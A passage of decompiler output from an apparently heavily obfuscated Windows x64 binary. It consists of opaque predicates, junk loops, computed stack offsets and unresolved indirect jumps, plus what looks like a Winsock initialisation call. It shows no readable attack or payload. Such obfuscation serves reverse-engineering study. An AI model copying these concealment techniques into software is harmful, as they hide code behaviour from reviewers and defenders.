                     *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x23520c5dU) + lVar17 +
                     0x1454) = uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
          } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1454) & 1) != 0);
        }
        uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0xe76a001c;
        uVar27 = uVar14 + 0x59b6c201;
        *(bool *)((longlong)auStack_68 +
                 (ulonglong)
                 (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0xba186129U ^
                 *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0xba186129U) + lVar17 + 0x1450)
             = (uVar27 + (uVar14 ^ uVar27) * 0x59b6c201 >> 0xc & 1) == 0;
        if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1450) & 1) == 0) {
          uVar14 = 0;
          do {
            uVar14 = uVar14 + 1;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x144c) =
                 uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
          } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x144c) & 1) != 0);
        }
        *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + -0x35d681f7;
        *(bool *)((longlong)auStack_68 + lVar17 + 0x1448) =
             ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^ (int)auStack_68 + 0x14eb + iVar13
              ^ 0x1a2436cb) * 0x41b19d80 >> 0x16 & 1) == 0;
        if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1448) & 1) == 0) {
          uVar14 = 0;
          do {
            uVar14 = uVar14 + 1;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1444) =
                 uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
          } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1444) & 1) != 0);
        }
        uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0xe2b8a54;
        *(bool *)((longlong)auStack_68 + lVar17 + 0x1440) =
             ((uVar14 * 0x29d1c680 ^ uVar14 * -0x65ac5c73 >> 0xd) >> 0xb & 1) == 0;
        if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1440) & 1) == 0) {
          uVar14 = 0;
          do {
            uVar14 = uVar14 + 1;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x143c) =
                 uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
          } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x143c) & 1) != 0);
        }
        *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + iVar13 + 0x65ea4e27;
        *(undefined8 *)((longlong)auStack_68 + lVar17) = 0x140078b9f;
        iVar15 = (*DAT_1400c3848)(0x202,(longlong)auStack_68 + lVar17 + 0x440);
        puVar33 = (undefined1 *)((longlong)auStack_68 + lVar17 + 0x28);
        uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0x3feb2ebf;
        uVar27 = uVar14 + 0xae5d7f67;
        *(bool *)((longlong)auStack_68 +
                 (ulonglong)
                 (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x92c7822bU ^
                 *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x92c7822bU) + lVar17 + 0x1438)
             = (uVar27 + (uVar14 ^ uVar27) * -0x51a28099 >> 0x15 & 1) == 0;
        puVar35 = (undefined1 *)((longlong)auStack_68 + lVar17 + 0x28);
        if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1438) & 1) == 0) {
          uVar14 = 0;
          do {
            uVar14 = uVar14 + 1;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1434) =
                 uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
          } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1434) & 1) != 0);
          uVar27 = (int)auStack_68 + 0x14eb + iVar13;
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
          bVar48 = (uVar27 | uVar14) + (uVar27 & uVar14) == uVar27 + uVar14;
          uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x7abf71baU ^ 0x49363991;
          uVar42 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x7abf71baU ^ 0x49363991;
          uVar14 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar27 ^ 0xc90af65) *
                   -0x5cec604f;
          if (((uVar14 >> 0x19 ^ uVar14 >> 5) & 1) == 0) {
            bVar48 = bVar48 && (uVar37 * 0x4a415800 | uVar37 * 0x3389482b >> 0x15) ==
                               (uVar42 * 0x4a415800 | uVar42 * 0x3389482b >> 0x15);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x1d13e056;
          uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x1d13e056;
          uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x93b79bce;
          uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x93b79bce;
          if (!(bool)((bVar48 | (uVar14 * 0x35c72080 ^ uVar14 * -0xb9471bf >> 0xd) ==
                                (uVar27 * 0x35c72080 ^ uVar27 * -0xb9471bf >> 0xd) + 1) &
                     (bVar48 | (uVar37 * 0x18c91380 ^ uVar37 * -0xbce6dd9 >> 0xd) ==
                               (uVar42 * 0x18c91380 ^ uVar42 * -0xbce6dd9 >> 0xd)))) {
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0x20) = 0x140078dc7;
            lVar18 = FUN_1400a69b0();
            lVar18 = -lVar18;
            puVar28 = (uint *)((longlong)auStack_68 + lVar18 + lVar17 + 0x28);
            *(undefined8 *)((longlong)auStack_68 + lVar18 + lVar17 + 0x20) = 0x140078dd7;
            lVar19 = FUN_1400a69b0();
            lVar19 = -lVar19;
            pdVar32 = (double *)((longlong)auStack_68 + lVar19 + lVar18 + lVar17 + 0x28);
            *(undefined8 *)((longlong)auStack_68 + lVar19 + lVar18 + lVar17 + 0x20) = 0x140078de7;
            lVar20 = FUN_1400a69b0();
            lVar20 = -lVar20;
            *puVar28 = 0x23364a32;
            uVar14 = (*puVar28 ^ 0x4c64bda4) * -0x61c8864f;
            uVar14 = uVar14 ^ uVar14 >> 7;
            *pdVar32 = (double)(int)uVar14;
            *puVar28 = (uint)(longlong)*pdVar32;
            *(undefined1 *)((longlong)auStack_68 + lVar20 + lVar19 + lVar18 + lVar17 + 0x28) = 0x5c;
            *(undefined1 *)((longlong)auStack_68 + lVar20 + lVar19 + lVar18 + lVar17 + 0x29) = 0x3f;
            *(undefined1 *)((longlong)auStack_68 + lVar20 + lVar19 + lVar18 + lVar17 + 0x2a) = 0x61;
            *(undefined1 *)((longlong)auStack_68 + lVar20 + lVar19 + lVar18 + lVar17 + 0x2b) = 0x68;
            uVar43 = CONCAT44(uVar14,uVar14);
            *(undefined8 *)((longlong)auStack_68 + lVar20 + lVar19 + lVar18 + lVar17 + 0x20) =
                 0x140078e43;
            lVar21 = FUN_1400a69b0();
            puVar33 = (undefined1 *)
                      ((longlong)auStack_68 + -lVar21 + lVar20 + lVar19 + lVar18 + lVar17 + 0x28);
            *(undefined8 *)
             ((longlong)auStack_68 + -lVar21 + lVar20 + lVar19 + lVar18 + lVar17 + 0x28) = uVar43;
          }
          puVar35 = puVar33;
        }
        uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0xc2789ae8;
        *(bool *)((longlong)auStack_68 + lVar17 + 0x1430) =
             ((uVar14 * 0x6d3f080 ^ uVar14 * 0x180da7e1 >> 0xd) >> 8 & 1) == 0;
        if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1430) & 1) == 0) {
          uVar14 = 0;
          do {
            uVar14 = uVar14 + 1;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x142c) =
                 uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
          } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x142c) & 1) != 0);
        }
        *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x500884b9;
        if (iVar15 == 0) {
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1418) =
               (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13) + 0x31cb0af3 ^ 0x51d7789b) * 0x601c7269 >> 0x17
               & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1418) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 +
                       (ulonglong)
                       (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0xa0502e7dU ^
                       *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0xa0502e7dU) + lVar17 +
                       0x1414) = uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1414) & 1) != 0);
          }
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1410) =
               ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0x95ef37cc) * -0x89a3180 >> 0x16 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1410) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x140c) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x140c) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + iVar13 + 0x64960651;
          *(undefined1 *)((longlong)auStack_68 + lVar17 + 0x14c3) = 0;
          *(undefined4 *)((longlong)auStack_68 + lVar17 + 0xff0) = 0;
          while( true ) {
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1408) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0x5b0cb9ae ^ 0x696387ff) * 0x79f28800 >>
                  0x18 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1408) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1404) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1404) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                 (int)auStack_68 + iVar13 + -0x6b9c720d;
            uVar41 = 0;
            if (*(int *)((longlong)auStack_68 + lVar17 + 0xff0) < 5) {
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1400) =
                   ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x62c4fd68) * 0x33527d80 >> 0x1e & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1400) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13fc) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13fc) & 1) != 0);
              }
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13f8) =
                   (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13) + 0x7887e009 ^ 0x5bff5f74) * 0x2378bf7d >>
                    0x1a & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13f8) & 1) == 0) {
                *(undefined1 **)((longlong)auStack_68 + lVar17 + 4000) = &LAB_140079491;
                UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 4000);
                    /* WARNING: Could not recover jumptable at 0x00014007948f. Too many branches */
                    /* WARNING: Treating indirect jump as call */
                (*UNRECOVERED_JUMPTABLE_00)(0,UNRECOVERED_JUMPTABLE_00);
                return;
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                   (int)auStack_68 + iVar13 + -0x484580e7;
              bVar25 = *(byte *)((longlong)auStack_68 + lVar17 + 0x14c3);
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13f0) =
                   ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x1cdc5377) * -0x2db6d080 >> 0x18 & 1) == 0
              ;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13f0) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13ec) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13ec) & 1) != 0);
              }
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x3c0daea1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13e8) =
                   ((uVar14 * 0x2338d80 ^ uVar14 * -0x23fb98e5 >> 0xd) >> 7 & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13e8) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13e4) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13e4) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                   (int)auStack_68 + iVar13 + 0x369047d1;
              bVar26 = (char)auStack_68 + -0x15 + (char)lVar17;
              bVar48 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) ==
                       *(int *)((longlong)auStack_68 + lVar17 + 0x14e4);
              uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x25393948U ^ 0x24ff0310;
              uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x25393948U ^ 0x24ff0310;
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                    (int)auStack_68 + 0x14eb + iVar13) + 0xb50f1745 ^ 0x1b55d7bf) * 0xe5ac0fb >>
                   0x1c & 1) == 0) {
                bVar48 = bVar48 && (uVar14 * 0x31d2c800 | uVar14 * 0x1c63a59 >> 0x15) ==
                                   (uVar27 * 0x31d2c800 | uVar27 * 0x1c63a59 >> 0x15);
              }
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xe0dacd0b;
              uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xe0dacd0b;
              uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x32ae1976;
              uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x32ae1976;
              puVar36 = puVar35;
              if (!(bool)((bVar48 | uVar14 + 0xc169e28d +
                                    (uVar14 ^ uVar14 + 0xc169e28d) * -0x3e961d73 ==
                                    uVar27 + 0xc169e28e +
                                    (uVar27 ^ uVar27 + 0xc169e28d) * -0x3e961d73) &
                         (bVar48 | (uVar37 * 0x6b97c780 ^ uVar37 * -0x3728d071 >> 0xd) ==
                                   (uVar42 * 0x6b97c780 ^ uVar42 * -0x3728d071 >> 0xd)))) {
                *(undefined8 *)(puVar35 + -8) = 0x1400797a1;
                lVar18 = FUN_1400a69b0();
                lVar18 = -lVar18;
                puVar28 = (uint *)(puVar35 + lVar18);
                *(undefined8 *)(puVar35 + lVar18 + -8) = 0x1400797b1;
                lVar19 = FUN_1400a69b0();
                lVar19 = -lVar19;
                pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x1400797c1;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                *puVar28 = 0x4453956d;
                uVar14 = (*puVar28 ^ 0x6aaed535) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar35[lVar20 + lVar19 + lVar18] = 0x2a;
                puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x32;
                puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x73;
                puVar35[lVar20 + lVar19 + lVar18 + 3] = 0xf;
                uVar43 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x14007981b;
                lVar21 = FUN_1400a69b0();
                puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
                *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
              }
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x8a99a4ca;
              *(bool *)((longlong)auStack_68 +
                       (ulonglong)
                       (uint)((*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x23e64de5) -
                             (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x23e64de5)) +
                       lVar17 + 0x13e0) =
                   ((uVar14 * 0x2787bf80 ^ uVar14 * 0x644f0f7f >> 0xd) >> 0xb & 1) == 0;
              puVar35 = puVar36;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13e0) & 1) == 0) {
                uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
                lVar18 = (longlong)auStack_68 + lVar17 + 0x14eb;
                uVar37 = uVar14 + (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                                  *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4));
                uVar38 = (uint)lVar18;
                uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar38 ^ 0xea7eb3a8;
                uVar42 = DAT_1400c3820 +
                         uVar27 + 0x72e4ecb0 + (uVar27 ^ uVar27 + 0x72e4ecb0) * 0x72e4ecb1;
                bVar24 = (byte)DAT_1400c3820 ^ (byte)lVar18;
                bVar12 = bVar24 & 0x1f;
                bVar24 = bVar24 & 0x1f;
                bVar48 = (ulonglong)
                         (((uVar14 << bVar12 | uVar14 >> 0x20 - bVar12) ^ uVar14 >> 0xd) *
                         0x372e72c3) % 0xffd ==
                         (ulonglong)
                         (((uVar37 << bVar24 | uVar37 >> 0x20 - bVar24) ^ uVar37 >> 0xd) *
                         -0x5ef094d5) % 0xffd;
                uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x769308d3U ^ 0x975ec04b
                ;
                uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x769308d3U ^ 0x975ec04b
                ;
                if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar38) + 0x3cb11c4f ^
                     0x176881) * 0x33a67800 >> 0x14 & 1) == 0) {
                  bVar48 = bVar48 && (uVar14 * 0x6e44c800 | uVar14 * -0x1e323767 >> 0x15) ==
                                     (uVar27 * 0x6e44c800 | uVar27 * -0x1e323767 >> 0x15);
                }
                uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xf06e4a6eU ^ 0x84ca2720
                ;
                uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xf06e4a6eU ^ 0x84ca2720
                ;
                uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xddd69814U ^ 0xe9763640
                ;
                uVar38 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xddd69814U ^ 0xe9763640
                ;
                DAT_1400c3820 = uVar42;
                if (!(bool)((bVar48 | (uVar14 * 0x236a7800 | uVar14 * 0x74a46d4f >> 0x15) ==
                                      (uVar27 * 0x236a7800 | uVar27 * 0x74a46d4f >> 0x15) + 1) &
                           (bVar48 | (uVar37 * 0x572a800 | uVar37 * 0x34a0ae55 >> 0x15) ==
                                     (uVar38 * 0x572a800 | uVar38 * 0x34a0ae55 >> 0x15)))) {
                  *(undefined8 *)(puVar36 + -8) = 0x140079a46;
                  lVar18 = FUN_1400a69b0();
                  lVar18 = -lVar18;
                  puVar28 = (uint *)(puVar36 + lVar18);
                  *(undefined8 *)(puVar36 + lVar18 + -8) = 0x140079a56;
                  lVar19 = FUN_1400a69b0();
                  lVar19 = -lVar19;
                  pdVar32 = (double *)(puVar36 + lVar19 + lVar18);
                  *(undefined8 *)(puVar36 + lVar19 + lVar18 + -8) = 0x140079a66;
                  lVar20 = FUN_1400a69b0();
                  lVar20 = -lVar20;
                  *puVar28 = 0x5d513334;
                  uVar14 = (*puVar28 ^ 0x1a778176) * -0x61c8864f;
                  uVar14 = uVar14 ^ uVar14 >> 7;
                  *pdVar32 = (double)(int)uVar14;
                  *puVar28 = (uint)(longlong)*pdVar32;
                  puVar36[lVar20 + lVar19 + lVar18] = 0x6b;
                  puVar36[lVar20 + lVar19 + lVar18 + 1] = 0x59;
                  puVar36[lVar20 + lVar19 + lVar18 + 2] = 0x5e;
                  puVar36[lVar20 + lVar19 + lVar18 + 3] = 3;
                  uVar43 = CONCAT44(uVar14,uVar14);
                  *(undefined8 *)(puVar36 + lVar20 + lVar19 + lVar18 + -8) = 0x140079ac0;
                  lVar21 = FUN_1400a69b0();
                  puVar35 = puVar36 + -lVar21 + lVar20 + lVar19 + lVar18;
                  *(undefined8 *)(puVar36 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
                }
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13dc) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13dc) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                   (int)auStack_68 + iVar13 + 0x264a13c1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13d8) =
                   (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13) + 0xc23fd6ac ^ 0x18f77125) * 0x453c4800 >>
                    0x1c & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13d8) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13d4) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13d4) & 1) != 0);
              }
              uVar41 = 0;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13d0) =
                   ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x83501cb0) * 0x6d84b380 >> 0x19 & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13d0) & 1) == 0) {
                uVar41 = 0;
                do {
                  uVar14 = (int)uVar41 + 1;
                  uVar41 = (ulonglong)uVar14;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13cc) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13cc) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                   (int)auStack_68 + iVar13 + -0x5fc2c461;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x2f315029;
              uVar27 = uVar14 + 0x32d7b050;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13c8) =
                   (uVar27 + (uVar14 ^ uVar27) * 0x32d7b051 >> 3 & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13c8) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13c4) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13c4) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                   (int)auStack_68 + iVar13 + -0x804c453;
              bVar25 = (bVar25 ^ 0xff) & bVar26 | bVar25 & (bVar26 ^ 0xff);
              uVar43 = CONCAT71((int7)(uVar41 >> 8),bVar25);
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x78d0b7bc;
              uVar27 = uVar14 + 0x2be179df;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13c0) =
                   (uVar27 + (uVar14 ^ uVar27) * 0x2be179df >> 0x15 & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13c0) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13bc) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13bc) & 1) != 0);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                   (int)auStack_68 + iVar13 + -0x6b703f65;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13;
              uVar27 = uVar14 + 0x2452da9a;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13b8) =
                   (uVar27 + (uVar14 ^ uVar27) * 0x2452da9b & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13b8) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13b4) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13b4) & 1) != 0);
              }
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13b0) =
                   (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13) + 0xae2fc9d9 ^ 0x8c1178e2) * -0xa762800 >>
                    0x1a & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13b0) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13ac) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13ac) & 1) != 0);
                *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf58) = 0x14007a01b;
                UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf58);
                    /* WARNING: Could not recover jumptable at 0x00014007a019. Too many branches */
                    /* WARNING: Treating indirect jump as call */
                (*UNRECOVERED_JUMPTABLE_00)(uVar43,UNRECOVERED_JUMPTABLE_00);
                return;
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) =
                   (int)auStack_68 + iVar13 + -0x734e19e1;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x6b94a8c9;
              uVar27 = uVar14 + 0x1109d777;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13a8) =
                   (uVar27 + (uVar14 ^ uVar27) * 0x1109d777 & 1) == 0;
              if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13a8) & 1) == 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  *(bool *)((longlong)auStack_68 + lVar17 + 0x13a4) =
                       uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
                } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x13a4) & 1) != 0);
                *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf90) = 0x14007a106;
                UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf90);
                    /* WARNING: Could not recover jumptable at 0x00014007a104. Too many branches */
                    /* WARNING: Treating indirect jump as call */
                (*UNRECOVERED_JUMPTABLE_00)(uVar43,UNRECOVERED_JUMPTABLE_00);
                return;
              }
              *(bool *)((longlong)auStack_68 + lVar17 + 0x13a0) =
                   (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13) + 0x32dfc686 ^ 0x4642b97a) * -0x14001800 >>
                    0x18 & 1) == 0;
